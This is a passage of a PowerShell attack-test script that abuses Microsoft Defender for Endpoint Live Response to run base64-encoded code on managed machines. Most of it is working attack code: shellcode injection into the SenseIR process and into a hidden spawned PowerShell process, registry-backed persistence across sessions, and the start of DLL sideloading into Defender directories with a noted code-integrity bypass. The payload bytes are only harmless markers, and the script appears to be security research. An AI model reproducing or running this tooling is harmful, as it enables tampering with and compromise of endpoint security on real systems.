    $cr25 = $prov25.CompileAssemblyFromSource($cp25, 'public class M25A { public static string R() { return "M25_CSHARP_PROVIDER: OK"; } }')
    Write-Output ($cr25.CompiledAssembly.GetType("M25A").GetMethod("R").Invoke($null,@()))
} catch { Write-Output "M25_ERR: $_" }

# Post-context
Write-Output "`n--- POST_CONTEXT ---"
Write-Output "POST_PID: $PID USER: $(whoami) LANG: $($ExecutionContext.SessionState.LanguageMode)"
$postPriv = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "POST_PRIVS: $postPriv CHANGED: $($postPriv -ne $privEn)"
Write-Output "*** MEGA_EXEC_COMPLETE ***"
'@
$results['A1_MEGA'] = Run-B64 -testName 'A1_MEGA' -machineId $machAId -machineName $machA -code $a1_code -timeout 300

# ---- LR DELIVERY VARIANT TESTS ----
Write-Host "`n--- LR DELIVERY VARIANTS ---"

# A2: Args-only with forbidden chars (st3_argsforbidden.ps1 — no script body, raw Args)
$a2_args = 'CHARS: $"<>\|,.:;' + "'" + '` pid=$PID host=$(hostname)'
$a2_body = @{
    Comment = "i17c_A2_ARGS"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_argsforbidden.ps1'},@{key='Args';value=$a2_args}) })
} | ConvertTo-Json -Depth 10
$results['A2_ARGS'] = Run-LR -testName 'A2_ARGS' -machineId $machAId -machineName $machA -body $a2_body

# A3: Multi-command API (2x RunScript in single API call)
$a3_c1 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "A3_CMD1: OK host=$(hostname) pid=$PID"'))
$a3_c2 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "A3_CMD2: OK host=$(hostname) pid=$PID"'))
$a3_body = @{
    Comment = "i17c_A3_MULTI"
    Commands = @(
        @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$a3_c1}) },
        @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$a3_c2}) }
    )
} | ConvertTo-Json -Depth 10
$results['A3_MULTI'] = Run-LR -testName 'A3_MULTI' -machineId $machAId -machineName $machA -body $a3_body
if ($results['A3_MULTI'].ActionId) {
    try {
        Ensure-Token
        $dl2 = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($results['A3_MULTI'].ActionId)/GetLiveResponseResultDownloadLink(index=1)" -Headers $script:headers
        $raw2 = (Invoke-WebRequest -Uri $dl2.value -UseBasicParsing).Content
        if ($raw2 -is [byte[]]) { $raw2 = [System.Text.Encoding]::UTF8.GetString($raw2) }
        if ($raw2.Length -gt 20 -and $raw2[0] -eq '{') { $p2 = $raw2 | ConvertFrom-Json; $out2 = $p2.script_output -replace '\\n',"`n" -replace '\\u0000','' } else { $out2 = $raw2 }
        Write-Host "A3_CMD2: $out2"
    } catch { Write-Host "A3_CMD2_ERR: $_" }
}

# A4: Cross-script (random library script as wrapper — proves no access control)
Ensure-Token
try {
    $libFiles = Invoke-RestMethod -Uri "$baseUri/api/libraryfiles" -Headers $script:headers
    $crossScript = ($libFiles.value | Where-Object { $_.fileName -like '*.ps1' -and $_.fileName -ne 'st3_b64exec.ps1' -and $_.fileName -ne 'st3_argsforbidden.ps1' } | Get-Random)
    if ($crossScript) {
        Write-Host "A4: Using $($crossScript.fileName) (uploaded by: $($crossScript.createdBy))"
        $a4_body = @{
            Comment = "i17c_A4_CROSS"
            Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value=$crossScript.fileName},@{key='Args';value='A4_CROSS_VERIFY'}) })
        } | ConvertTo-Json -Depth 10
        $results['A4_CROSS'] = Run-LR -testName 'A4_CROSS' -machineId $machAId -machineName $machA -body $a4_body
    } else { Write-Host "A4: No other .ps1 scripts in library" }
} catch { Write-Host "A4_ERR: $_" }

# A5: .py extension (SenseIR wraps ALL extensions as .ps1)
$a5_body = @{
    Comment = "i17c_A5_PY"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='test14.py'},@{key='Args';value='Write-Output "A5_PY: OK pid=$PID host=$(hostname)"'}) })
} | ConvertTo-Json -Depth 10
$results['A5_PY'] = Run-LR -testName 'A5_PY' -machineId $machAId -machineName $machA -body $a5_body

# A6: .txt extension (SenseIR wraps as .ps1)
$a6_body = @{
    Comment = "i17c_A6_TXT"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='test14.txt'},@{key='Args';value='Write-Output "A6_TXT: OK pid=$PID host=$(hostname)"'}) })
} | ConvertTo-Json -Depth 10
$results['A6_TXT'] = Run-LR -testName 'A6_TXT' -machineId $machAId -machineName $machA -body $a6_body

Write-Host "`n=== TEST A COMPLETE ==="

# ##############################################################
# TEST B: CROSS-SESSION INJECTION [$machB]
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST B: CROSS-SESSION INJECTION [$machB]"
Write-Host "######################################################"

# B1: SenseIR parent injection + breakaway spawn + inject
$b1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== INJECT_SESSION_1 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
Write-Output "PARENT: $((Get-Process -Id $ppid -EA SilentlyContinue).ProcessName) PID=$ppid"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"

$sig = @"
using System;using System.Runtime.InteropServices;
public class I17Inj {
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")] public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")] public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h,IntPtr a,uint ss,IntPtr sa,IntPtr p,uint f,out IntPtr tid);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")] public static extern int GetLastError();
[StructLayout(LayoutKind.Sequential,CharSet=CharSet.Unicode)]
public struct SI{public int cb;public string r,d,t;public int x,y,xs,ys,xc,yc,fa,fl;public short sw,cr;public IntPtr r2,hi,ho,he;}
[StructLayout(LayoutKind.Sequential)]
public struct PI{public IntPtr hP,hT;public int pid,tid;}
[DllImport("kernel32.dll",CharSet=CharSet.Unicode,SetLastError=true)]
public static extern bool CreateProcessW(string app,string cmd,IntPtr pa,IntPtr ta,bool inh,uint fl,IntPtr env,string dir,ref SI si,ref PI pi);
}
"@
Add-Type -TypeDefinition $sig -Language CSharp
Write-Output "ADD_TYPE: OK"

# SenseIR probe (key masks only)
Write-Output "`n--- SENSEIR_PROBE ---"
foreach ($m in @(@{N='ALL_ACCESS';V=[uint32]0x1FFFFF},@{N='VMW_VMOP_CRT';V=[uint32]0x2A},@{N='SUSPEND_TERM';V=[uint32]0x801})) {
    $h=[I17Inj]::OpenProcess($m.V,$false,$ppid);$ok=$h-ne[IntPtr]::Zero
    Write-Output "  $($m.N): $(if($ok){'OK'}else{'DENIED'})"
    if($ok){[I17Inj]::CloseHandle($h)|Out-Null}
}

# Try inject into SenseIR (parent)
Write-Output "`n--- SENSEIR_INJECT ---"
$injTarget = $null
$injMethod = 'NONE'
$siH = [I17Inj]::OpenProcess([uint32]0x1FFFFF, $false, $ppid)
$siErr = [I17Inj]::GetLastError()
Write-Output "SENSEIR_OPEN(ALL): h=$siH err=$siErr"
if ($siH -eq [IntPtr]::Zero) {
    $siH = [I17Inj]::OpenProcess([uint32]0x002A, $false, $ppid)
    $siErr = [I17Inj]::GetLastError()
    Write-Output "SENSEIR_OPEN(VMW|VMOP|CRT): h=$siH err=$siErr"
}

if ($siH -ne [IntPtr]::Zero) {
    $alloc = [I17Inj]::VirtualAllocEx($siH, [IntPtr]::Zero, [uint32]4096, [uint32]0x3000, [uint32]0x04)
    Write-Output "SENSEIR_ALLOC: $alloc"
    if ($alloc -ne [IntPtr]::Zero) {
        $sc = [byte[]]::new(64); for($i=0;$i-lt60;$i++){$sc[$i]=0x90}
        $sc[60]=0x49;$sc[61]=0x31;$sc[62]=0x37;$sc[63]=0xC3
        $w=[IntPtr]::Zero
        $wOk=[I17Inj]::WriteProcessMemory($siH,$alloc,$sc,[uint32]64,[ref]$w)
        Write-Output "SENSEIR_WRITE: ok=$wOk"
        if ($wOk) {
            $oldP=[uint32]0
            [I17Inj]::VirtualProtectEx($siH,$alloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null
            $ntTh=[IntPtr]::Zero
            $ntSt=[I17Inj]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$siH,$alloc,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
            Write-Output "SENSEIR_NTCRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"
            if ($ntTh -ne [IntPtr]::Zero) {
                $wait=[I17Inj]::WaitForSingleObject($ntTh,5000)
                Write-Output "SENSEIR_WAIT: $wait"
                [I17Inj]::CloseHandle($ntTh)|Out-Null
                $injTarget = $ppid
                $injMethod = 'SENSEIR_NTCRT'
                Write-Output "SENSEIR_INJECT: SUCCESS"
            } else {
                # Fallback: try CRT
                $tid=[IntPtr]::Zero
                $crtH=[I17Inj]::CreateRemoteThread($siH,[IntPtr]::Zero,[uint32]0,$alloc,[IntPtr]::Zero,[uint32]0,[ref]$tid)
                $crtErr=[I17Inj]::GetLastError()
                Write-Output "SENSEIR_CRT: h=$crtH err=$crtErr"
                if ($crtH -ne [IntPtr]::Zero) {
                    [I17Inj]::WaitForSingleObject($crtH,5000)|Out-Null
                    [I17Inj]::CloseHandle($crtH)|Out-Null
                    $injTarget = $ppid
                    $injMethod = 'SENSEIR_CRT'
                    Write-Output "SENSEIR_INJECT: SUCCESS (CRT fallback)"
                } else {
                    Write-Output "SENSEIR_INJECT: FAILED - PPL blocks thread creation"
                }
            }
        }
    } else { Write-Output "SENSEIR_ALLOC: FAILED" }
    [I17Inj]::CloseHandle($siH)|Out-Null
} else { Write-Output "SENSEIR_INJECT: CANNOT_OPEN - PPL blocks access" }

# Breakaway spawn as fallback
if (-not $injTarget) {
    Write-Output "`n--- BREAKAWAY_SPAWN ---"
    $si = New-Object I17Inj+SI
    $si.cb = [Runtime.InteropServices.Marshal]::SizeOf([type][I17Inj+SI])
    $pi = New-Object I17Inj+PI

    $loopCmd = 'while($true){Start-Sleep 30}'
    $encB64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($loopCmd))
    $cmdLine = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoP -W Hidden -EncodedCommand $encB64"
    $flags = [uint32](0x01000000 -bor 0x08000000 -bor 0x08)

    $createOk = [I17Inj]::CreateProcessW($null, $cmdLine, [IntPtr]::Zero, [IntPtr]::Zero, $false, $flags, [IntPtr]::Zero, $null, [ref]$si, [ref]$pi)
    $createErr = [I17Inj]::GetLastError()
    Write-Output "BREAKAWAY: ok=$createOk err=$createErr pid=$($pi.pid)"
    if ($pi.hT -and $pi.hT -ne [IntPtr]::Zero) { [I17Inj]::CloseHandle($pi.hT)|Out-Null }

    if (-not $createOk) {
        Write-Output "FALLBACK: Process::Start"
        try {
            $psi = [Diagnostics.ProcessStartInfo]::new()
            $psi.FileName = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
            $psi.Arguments = "-NoP -W Hidden -EncodedCommand $encB64"
            $psi.UseShellExecute = $false
            $psi.CreateNoWindow = $true
            $proc = [Diagnostics.Process]::Start($psi)
            $brkPid = $proc.Id
            $createOk = $true
            Write-Output "FALLBACK: pid=$brkPid"
        } catch { Write-Output "FALLBACK_ERR: $_" }
    } else { $brkPid = $pi.pid }

    if ($createOk -and $brkPid -gt 0) {
        Start-Sleep 2
        $brkAlive = $false
        try { Get-Process -Id $brkPid -EA Stop | Out-Null; $brkAlive = $true } catch {}
        Write-Output "BREAKAWAY_ALIVE: $brkAlive PID=$brkPid"

        if ($brkAlive) {
            Write-Output "`n--- INJECT_BREAKAWAY ---"
            $hProc = [I17Inj]::OpenProcess([uint32]0x1F0FFF, $false, $brkPid)
            Write-Output "OPEN: h=$hProc"
            $alloc = [I17Inj]::VirtualAllocEx($hProc, [IntPtr]::Zero, [uint32]4096, [uint32]0x3000, [uint32]0x04)
            Write-Output "ALLOC: $alloc"
            $sc = [byte[]]::new(64); for($i=0;$i-lt60;$i++){$sc[$i]=0x90}
            $sc[60]=0x49;$sc[61]=0x31;$sc[62]=0x37;$sc[63]=0xC3
            $w=[IntPtr]::Zero
            $wOk=[I17Inj]::WriteProcessMemory($hProc,$alloc,$sc,[uint32]64,[ref]$w)
            Write-Output "WRITE: ok=$wOk"
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [I17Inj]::ReadProcessMemory($hProc,$alloc,$rb,[uint32]64,[ref]$rr)|Out-Null
            $match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "VERIFY: match=$match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
            $oldP=[uint32]0
            [I17Inj]::VirtualProtectEx($hProc,$alloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null
            $ntTh=[IntPtr]::Zero
            $ntSt=[I17Inj]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
            Write-Output "NTCRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"
            if ($ntTh -ne [IntPtr]::Zero) {
                $wait=[I17Inj]::WaitForSingleObject($ntTh,5000)
                Write-Output "WAIT: $wait"
                [I17Inj]::CloseHandle($ntTh)|Out-Null
            }
            [I17Inj]::CloseHandle($hProc)|Out-Null
            $injTarget = $brkPid
            $injMethod = 'BREAKAWAY_NTCRT'
        }
    }
}

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
if ($injTarget) {
    $allocVal = if ($alloc -and $alloc -ne [IntPtr]::Zero) { $alloc.ToInt64() } else { 0 }
    @{
        session=1; target_pid=[int]$injTarget; alloc_addr=$allocVal; method=$injMethod
        my_pid=$PID; parent_pid=$ppid; boot_time=$bootTime
        inject_time=(Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
    } | ConvertTo-Json | Set-Content "$outDir\i17_inject_state.json" -Force
    New-Item -Path 'HKLM:\SOFTWARE\iter17_inject' -Force | Out-Null
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_inject' -Name 'target_pid' -Value ([int]$injTarget) -Force
    Set-ItemProperty 'HKLM:\SOFTWARE\iter17_inject' -Name 'alloc_addr' -Value $allocVal -Force
    Write-Output "STATE: saved target=$injTarget method=$injMethod alloc=$alloc"
} else {
    Write-Output "INJECT: ALL_METHODS_FAILED"
}
Write-Output "*** INJECT_S1_COMPLETE ***"
'@
$results['B1_INJECT'] = Run-B64 -testName 'B1_INJECT' -machineId $machBId -machineName $machB -code $b1_code -timeout 300

# B2: Session gap
Write-Host "`n--- SESSION GAP: 45s ---"
Start-Sleep 45

# B3: Verify survived + reuse
$b3_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== INJECT_SESSION_2 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"

$sig = @"
using System; using System.Runtime.InteropServices;
public class I17V2 {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr w);
    [DllImport("kernel32.dll")] public static extern bool VirtualProtectEx(IntPtr h, IntPtr a, uint s, uint n, out uint o);
    [DllImport("ntdll.dll")] public static extern int NtCreateThreadEx(out IntPtr th, int acc, IntPtr oa, IntPtr ph, IntPtr sa, IntPtr arg, bool sus, uint s0, uint sC, uint sR, IntPtr buf);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern int GetLastError();
}
"@
Add-Type -TypeDefinition $sig -Language CSharp

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i17_inject_state.json"
Write-Output "STATE_FILE: $(Test-Path $stateFile)"

$regPid = $null
try { $regPid = (Get-ItemProperty 'HKLM:\SOFTWARE\iter17_inject' -EA SilentlyContinue).target_pid } catch {}
Write-Output "REG_TARGET_PID: $regPid"

if (Test-Path $stateFile) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    Write-Output "S1_TARGET: $($state.target_pid) METHOD: $($state.method)"
    Write-Output "S1_ALLOC: $($state.alloc_addr)"
    Write-Output "S1_PID=$($state.my_pid) S2_PID=$PID CHANGED=$($state.my_pid -ne $PID)"
    Write-Output "S1_PARENT=$($state.parent_pid) S2_PARENT=$ppid"

    $tgtAlive = $false
    if ($state.target_pid -gt 0) {
        try { Get-Process -Id $state.target_pid -EA Stop | Out-Null; $tgtAlive = $true } catch {}
    }
    Write-Output "`nTARGET_ALIVE: $tgtAlive"

    if ($tgtAlive) {
        $hProc = [I17V2]::OpenProcess([uint32]0x1F0FFF, $false, [int]$state.target_pid)
        Write-Output "REOPEN: h=$hProc"

        if ($hProc -ne [IntPtr]::Zero) {
            # Check S1 injection marker
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [I17V2]::ReadProcessMemory($hProc,[IntPtr]$state.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1Match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MEMORY: marker=$s1Match bytes=$($rb[60]).$($rb[61]).$($rb[62]) ret=$($rb[63])"
            Write-Output "INJECTION_SURVIVED: $s1Match"
            Write-Output "REINJECTION_NEEDED: False"

            # Reuse: new alloc + NtCreateThreadEx
            Write-Output "`n--- REUSE ---"
            $sc2=[byte[]]::new(64); for($i=0;$i-lt60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0x53;$sc2[61]=0x32;$sc2[62]=0x49;$sc2[63]=0xC3
            $alloc2=[I17V2]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
            Write-Output "S2_ALLOC: $alloc2"
            $w2=[IntPtr]::Zero
            [I17V2]::WriteProcessMemory($hProc,$alloc2,$sc2,[uint32]64,[ref]$w2)|Out-Null
            $oldP2=[uint32]0
            [I17V2]::VirtualProtectEx($hProc,$alloc2,[uint32]4096,[uint32]0x20,[ref]$oldP2)|Out-Null
            $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
            [I17V2]::ReadProcessMemory($hProc,$alloc2,$rb2,[uint32]64,[ref]$rr2)|Out-Null
            $s2Match=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
            Write-Output "S2_VERIFY: match=$s2Match"
            $ntTh2=[IntPtr]::Zero
            $ntSt2=[I17V2]::NtCreateThreadEx([ref]$ntTh2,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc2,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
            Write-Output "S2_NTCRT: status=0x$($ntSt2.ToString('X8')) thread=$ntTh2"
            if ($ntTh2 -ne [IntPtr]::Zero) {
                $wait2=[I17V2]::WaitForSingleObject($ntTh2,[uint32]5000)
                Write-Output "S2_WAIT: $wait2"
                [I17V2]::CloseHandle($ntTh2)|Out-Null
                Write-Output "REUSE_SUCCESS: True"
            }
            [I17V2]::CloseHandle($hProc)|Out-Null

            $state.session = 2
            $state | Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
            $state | Add-Member -NotePropertyName 's2_parent' -NotePropertyValue $ppid -Force
            if ($alloc2 -ne [IntPtr]::Zero) { $state | Add-Member -NotePropertyName 's2_alloc' -NotePropertyValue $alloc2.ToInt64() -Force }
            $state | ConvertTo-Json | Set-Content $stateFile -Force
        }
    } else {
        Write-Output "TARGET_DIED: cross-session persistence FAILED"
        Write-Output "METHOD_WAS: $($state.method)"
    }
}

Write-Output "`n--- SENSEIR_S2 ---"
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) { Write-Output "SENSEIR_PID: $($siP.Id) (S1_parent=$($state.parent_pid) same=$($siP.Id -eq $state.parent_pid))" }
Write-Output "*** INJECT_S2_COMPLETE ***"
'@
$results['B3_VERIFY'] = Run-B64 -testName 'B3_VERIFY' -machineId $machBId -machineName $machB -code $b3_code -timeout 300

# B4: Third session - final verify + cleanup
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

$b4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== INJECT_SESSION_3 ==="
Write-Output "PID=$PID HOST=$(hostname)"

$sig = @"
using System; using System.Runtime.InteropServices;
public class I17F2 {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern bool TerminateProcess(IntPtr h, uint code);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig -Language CSharp

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i17_inject_state.json"
if (Test-Path $stateFile) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    Write-Output "SESSIONS: $($state.session)"
    Write-Output "PIDS: S1=$($state.my_pid) S2=$($state.s2_pid) S3=$PID"

    $tgtAlive = $false
    if ($state.target_pid -gt 0) {
        try { Get-Process -Id $state.target_pid -EA Stop | Out-Null; $tgtAlive = $true } catch {}
    }
    Write-Output "TARGET_ALIVE_S3: $tgtAlive (survived $($state.session) sessions)"

    if ($tgtAlive) {
        $hProc = [I17F2]::OpenProcess([uint32]0x1F0FFF, $false, [int]$state.target_pid)
        if ($hProc -ne [IntPtr]::Zero) {
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [I17F2]::ReadProcessMemory($hProc,[IntPtr]$state.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1Ok=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1Ok ($($rb[60]).$($rb[61]).$($rb[62]))"

            if ($state.s2_alloc) {
                $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
                [I17F2]::ReadProcessMemory($hProc,[IntPtr]$state.s2_alloc,$rb2,[uint32]64,[ref]$rr2)|Out-Null
                $s2Ok=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
                Write-Output "S2_MARKER: $s2Ok ($($rb2[60]).$($rb2[61]).$($rb2[62]))"
            }

            Write-Output "SESSIONS_SURVIVED: 3"
            Write-Output "REINJECTION_COUNT: 0"

            $killOk = [I17F2]::TerminateProcess($hProc, [uint32]0)
            Write-Output "TERMINATE: $killOk"
            [I17F2]::CloseHandle($hProc)|Out-Null
        }
    } else {
        Write-Output "TARGET_DIED_BEFORE_S3"
    }
    Remove-Item $stateFile -Force -EA SilentlyContinue
    Write-Output "STATE: deleted"
}
try { Remove-Item 'HKLM:\SOFTWARE\iter17_inject' -Recurse -Force -EA SilentlyContinue; Write-Output "REG: deleted" } catch {}
Write-Output "*** INJECT_S3_DONE ***"
'@
$results['B4_CLEANUP'] = Run-B64 -testName 'B4_CLEANUP' -machineId $machBId -machineName $machB -code $b4_code -timeout 120
Write-Host "`n=== TEST B COMPLETE ==="

# ##############################################################
# TEST C: DLL SIDELOAD + REBOOT [$machC]
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST C: DLL SIDELOAD + REBOOT [$machC]"
Write-Host "######################################################"

# C1a: PutFile pre-compiled DLL
Write-Host "[C1a] PutFile i17_sideload.dll..."
Ensure-Token
$c1a_actionId = $null
try {
    $c1a_body = @{
        Comment = "i17c_C1a_PUTFILE"
        Commands = @(@{ type='PutFile'; params=@(@{key='FileName';value='i17_sideload.dll'}) })
    } | ConvertTo-Json -Depth 10
    $c1a_resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machCId/runliveresponse" -Method POST -Headers $script:headers -Body $c1a_body
    $c1a_actionId = $c1a_resp.id
    Write-Host "[C1a] ActionId=$c1a_actionId"
    $c1a_deadline = (Get-Date).AddSeconds(120)
    while ((Get-Date) -lt $c1a_deadline) {
        Start-Sleep 10; Ensure-Token
        $c1a_st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$c1a_actionId" -Headers $script:headers
        if ($c1a_st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
            Write-Host "[C1a] PutFile: $($c1a_st.status)"; break
        }
    }
} catch { Write-Host "[C1a] ERR: $_" }
Start-Sleep 10

# C1: Deploy DLL (simplified - just copy from PutFile location)
$c1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== DLL_SIDELOAD_DEPLOY ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$bootTime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp = Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

# Find PutFile'd DLL
$dlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
$psDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$sourceDll = $null
if (Test-Path "$dlDir\i17_sideload.dll") { $sourceDll = "$dlDir\i17_sideload.dll"; Write-Output "SOURCE: Downloads" }
elseif (Test-Path "$psDir\i17_sideload.dll") { $sourceDll = "$psDir\i17_sideload.dll"; Write-Output "SOURCE: PSScriptOutputs" }
else {
    $search = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' -Recurse -Filter 'i17_sideload.dll' -EA SilentlyContinue | Select-Object -First 1
    if ($search) { $sourceDll = $search.FullName; Write-Output "SOURCE: $($search.DirectoryName)" }
}

if (-not $sourceDll) { Write-Output "DLL_NOT_FOUND"; Write-Output "*** DLL_DEPLOY_FAILED ***"; return }
Write-Output "SOURCE_DLL: $sourceDll size=$((Get-Item $sourceDll).Length)"

# Verify assembly (Load bytes to bypass code integrity signature check)
try {
    $asm = [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($sourceDll))
    $type = $asm.GetType("I17Sideload")
    Write-Output "SOURCE_EXEC: $($type.GetMethod('Execute').Invoke($null, @()))"
} catch { Write-Output "SOURCE_ERR: $_"; return }

# Get MsSense dir
$msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
$msDir = if ($msProc) { Split-Path $msProc.Path } else { $null }
if (-not $msDir) {
    foreach ($d in @('C:\Program Files\Windows Defender Advanced Threat Protection','C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection')) {
        if (Test-Path $d) { $msDir = $d; break }
    }
}
Write-Output "MSSENSE_DIR: $msDir"

$sourceBytes = [IO.File]::ReadAllBytes($sourceDll)

# Deploy copies
Write-Output "`n--- DEPLOY ---"
$senseIRDir = $null
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) { $senseIRDir = Split-Path $siP.Path }

$deployTargets = @(
    @{Dir=$msDir; Name='version.dll'},
    @{Dir=$msDir; Name='dbghelp.dll'}
)
if ($senseIRDir) {
    $deployTargets += @{Dir=$senseIRDir; Name='version.dll'}
    $deployTargets += @{Dir=$senseIRDir; Name='dbghelp.dll'}
}
$deployTargets += @{Dir='C:\Program Files\Windows Defender Advanced Threat Protection'; Name='wintrust.dll'}
